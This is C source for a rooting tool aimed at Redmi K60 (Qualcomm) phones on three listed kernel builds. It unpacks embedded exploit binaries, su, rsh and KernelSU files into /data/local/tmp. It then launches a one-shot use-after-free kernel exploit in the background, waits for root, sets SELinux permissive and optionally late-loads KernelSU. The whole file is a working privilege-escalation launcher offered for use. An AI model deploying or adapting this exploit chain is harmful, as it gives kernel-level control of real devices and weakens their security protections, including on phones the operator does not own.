// mi_k60_root: one-file root (+ optional KernelSU) for Redmi K60 (Qualcomm)
// kernels:
//   5.10.198-android12-9-00085-g226a9632f13d-ab11136126
//   5.10.226-android12-9-00064-gea4a6f067d3f-ab12969919
//   5.10.236-android12-9-00003-gfb24cf99ad97-ab14313284
//
// usage:
//   mi_k60_root_nopw [ksu] [--force] [--v 198|226|236]
//   mi_k60_root_nopw  # auto-detects the K60 kernel, plain root + SELinux permissive
//   mi_k60_root_nopw ksu # root + KernelSU late-load
#define _GNU_SOURCE
#include <ctype.h>
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <strings.h>
#include <sys/stat.h>
#include <sys/types.h>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <unistd.h>

#define D "/data/local/tmp"

extern const unsigned char b198k_start[], b198k_end[];
extern const unsigned char b226k_start[], b226k_end[];
extern const unsigned char b236k_start[], b236k_end[];
extern const unsigned char brsh_start[], brsh_end[];
extern const unsigned char bsu_start[], bsu_end[];
extern const unsigned char bns_start[], bns_end[];
extern const unsigned char bksud_start[], bksud_end[];
extern const unsigned char bapk_start[], bapk_end[];

#define BLOB(sym, lenp) do { *(lenp) = (unsigned)(sym##_end - sym##_start); } while (0)

static int write_file(const char *path, const unsigned char *data,
                      unsigned int len, mode_t mode)
{
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, mode);
    unsigned int off = 0;

    if (fd < 0) return -1;
    while (off < len) {
        ssize_t n = write(fd, data + off, len - off);
        if (n <= 0) { close(fd); return -1; }
        off += (unsigned int)n;
    }
    fchmod(fd, mode);
    close(fd);
    return 0;
}

/* returns 1 = 198 profile, 2 = 226 profile, 3 = 236 profile, 0 = unknown */
static int k60_target(void)
{
    struct utsname u;
    if (uname(&u) != 0) return 0;
    if (strstr(u.release, "5.10.198") &&
        (strstr(u.release, "226a9632f13d") || strstr(u.release, "ab11136126")))
        return 1;
    if (strstr(u.release, "5.10.226") &&
        (strstr(u.release, "ea4a6f067d3f") || strstr(u.release, "ab12969919")))
        return 2;
    if (strstr(u.release, "5.10.236") &&
        (strstr(u.release, "fb24cf99ad97") || strstr(u.release, "ab14313284")))
        return 3;
    return 0;
}


static int su_works(void)
{
    return system(D "/su -c 'echo ok' >/dev/null 2>&1") == 0;
}

static void usage(void)
{
    puts("usage: mi_k60_root_nopw [ksu] [--force] [--v 198|226|236]");
    puts("  Redmi K60 (Qualcomm): 5.10.198 (226a9632f13d), 5.10.226 (ea4a6f067d3f) or 5.10.236 (fb24cf99ad97)");
    puts("  ksu: also install/late-load KernelSU (needs the KSU app once, SuCompat on)");
}

int main(int argc, char **argv)
{
    const unsigned char *exe = NULL;
    unsigned int exe_len = 0, len = 0;
    int want_ksu = 0, force = 0, forced = 0, tgt = 0, i, ok = 0;
    pid_t pid;

    for (i = 1; i < argc; i++) {
        const char *a = argv[i];
        if (!strcasecmp(a, "ksu") || !strcmp(a, "--ksu")) {
            want_ksu = 1;
        } else if (!strcmp(a, "--force")) {
            force = 1;
        } else if (!strcmp(a, "-h") || !strcmp(a, "--help")) {
            usage();
            return 0;
        } else if (!strcasecmp(a, "236k") || !strcasecmp(a, "k60") ||
                   !strcmp(a, "236") || !strcmp(a, "--v") || !strcmp(a, "-v") ||
                   !strcmp(a, "--target") || !strcmp(a, "-t")) {
            if (!strcmp(a, "236") || !strcasecmp(a, "236k"))
                forced = 2;
            else if (!strcasecmp(a, "k60"))
                forced = 1;
            else {
                if (i + 1 >= argc) { usage(); return 2; }
                i++;
                if (!strcmp(argv[i], "198") || !strcasecmp(argv[i], "198k"))
                    forced = 1;
                else if (!strcmp(argv[i], "226") || !strcasecmp(argv[i], "226k"))
                    forced = 2;
                else if (!strcmp(argv[i], "236") || !strcasecmp(argv[i], "236k"))
                    forced = 3;
                else { usage(); return 2; }
            }
        } else if (!strcmp(a, "198") || !strcasecmp(a, "198k")) {
            forced = 1;
        } else if (!strcmp(a, "226") || !strcasecmp(a, "226k")) {
            forced = 2;
        } else {
            usage();
            return 2;
        }
    }


    tgt = k60_target();
    if (!tgt && forced) tgt = forced;
    if (!tgt && force) {
        struct utsname u;
        if (uname(&u) == 0 && strstr(u.release, "5.10.198")) tgt = 1;
        else if (uname(&u) == 0 && strstr(u.release, "5.10.226")) tgt = 2;
        else tgt = 3;
    }
    if (!tgt) {
        struct utsname u;
        uname(&u);
        printf("[-] this tool is for Redmi K60 (Qualcomm) 5.10.198 / 226 / 236 only\n");
        printf("[-] current kernel: %s\n", u.release);
        puts("    (use --force to skip this check)");
        return 4;
    }
    if (tgt == 1) {
        exe = b198k_start;
        BLOB(b198k, &exe_len);
        printf("[*] K60 root: 5.10.198 (Qualcomm, 226a9632f13d)%s\n",
               want_ksu ? " + KernelSU" : "");
    } else if (tgt == 2) {
        exe = b226k_start;
        BLOB(b226k, &exe_len);
        printf("[*] K60 root: 5.10.226 (Qualcomm, ea4a6f067d3f)%s\n",
               want_ksu ? " + KernelSU" : "");
    } else {
        exe = b236k_start;
        BLOB(b236k, &exe_len);
        printf("[*] K60 root: 5.10.236 (Qualcomm, fb24cf99ad97)%s\n",
               want_ksu ? " + KernelSU" : "");
    }

    if (write_file(D "/.k60_target", exe, exe_len, 0755) != 0 ||
        write_file(D "/rsh", brsh_start, (unsigned)(brsh_end - brsh_start), 0755) != 0 ||
        write_file(D "/su", bsu_start, (unsigned)(bsu_end - bsu_start), 0755) != 0 ||
        write_file(D "/ns_install", bns_start, (unsigned)(bns_end - bns_start), 0755) != 0) {
        perror("write");
        return 5;
    }

    if (want_ksu) {
        BLOB(bksud, &len);
        if (write_file(D "/ksud", bksud_start, len, 0755) != 0) {
            perror("write ksud");
            return 5;
        }
        if (write_file(D "/.k60_ksu.apk", bapk_start,
                       (unsigned)(bapk_end - bapk_start), 0644) != 0) {
            perror("write apk");
            return 5;
        }
        if (system("pm list packages 2>/dev/null | grep -q me.weishu.kernelsu") != 0) {
            puts("[*] installing KernelSU manager");
            system("pm install -r " D "/.k60_ksu.apk 2>&1 | tail -1");
        }
    }

    puts("[*] starting exploit");
    fflush(stdout);
    pid = fork();
    if (pid == 0) {
        int fd;
        setsid();
        fd = open(D "/k60_root.log", O_WRONLY | O_CREAT | O_TRUNC, 0666);
        if (fd >= 0) { dup2(fd, 1); dup2(fd, 2); if (fd > 2) close(fd); }
        fd = open("/dev/null", O_RDONLY);
        if (fd >= 0) { dup2(fd, 0); close(fd); }
        execl(D "/.k60_target", "mi_k60_root_nopw", (char *)NULL);
        _exit(127);
    }
    if (pid < 0) { perror("fork"); return 5; }

    for (i = 0; i < 150; i++) {
        sleep(1);
        if (su_works()) { ok = 1; break; }
    }
    if (!ok) {
        puts("[-] exploit did not come up (UAF is one-shot; reboot and retry)");
        return 6;
    }

    puts("[+] root ready:");
    fflush(stdout);
    system(D "/su -c 'id; getenforce'");

    if (want_ksu) {
        puts("[*] KernelSU late-load");
        fflush(stdout);
        system(D "/su -c '" D "/ksud late-load'");
        system("grep kernelsu /proc/modules || echo '[-] kernelsu not in /proc/modules'");
        system("getenforce");
        puts("[+] KSU active for this boot.");
        puts("    On the phone: KernelSU -> Settings -> enable SuCompat,");
        puts("    then: adb shell /system/bin/su -c id  (allow shell once)");
        puts("[!] ghostlock su is disabled after late-load (SELinux enforcing).");
    } else {
        puts("[+] done: adb shell su -c \"cmd\" works (this boot only)");
    }
    return 0;
}
